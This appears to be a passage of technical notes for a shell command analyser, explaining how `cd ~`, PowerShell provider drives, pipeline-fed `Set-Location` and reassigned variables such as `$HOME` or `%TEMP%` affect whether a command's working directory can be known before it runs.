`~` is the home of the provider the folder is in, and only the file system
has one. So after a `cd` to one of these, `cd ~` fails and the line stays
where it was:

- the registry or `Function:`;
- a provider path;
- a place only known when it runs.

There a path starting with `~` is only known when it runs, and so is a `cd`
with no path. A `Set-Location` or `Push-Location` that is not the first
stage of its pipeline gets its path from the pipeline, not from home.

A drive's name may hold any character but `/ \ . ~`, a separator and a
wildcard (`my_reg:`). So any such name before a colon, other than one
letter, is a drive that is not a disk. The line may make a drive
(`New-PSDrive`, `ndr`, `mount`) anywhere in its text, even after the `cd`
(a function body, a loop). Then a single letter in a `cd` (`cd X:`) may be
that drive and not a disk, so the place is only known when it runs. Without
one, a letter is a disk.

After a `cd` to a known place on the file system, the device is read as
written for every command. cmd and POSIX have no other provider.

A variable that names a place (`$HOME`, `%TEMP%`, `$env:TEMP`) stops naming
it once the line sets it anywhere: `TMPDIR=$HOME`, `set TEMP=...`, `unset
HOME`.
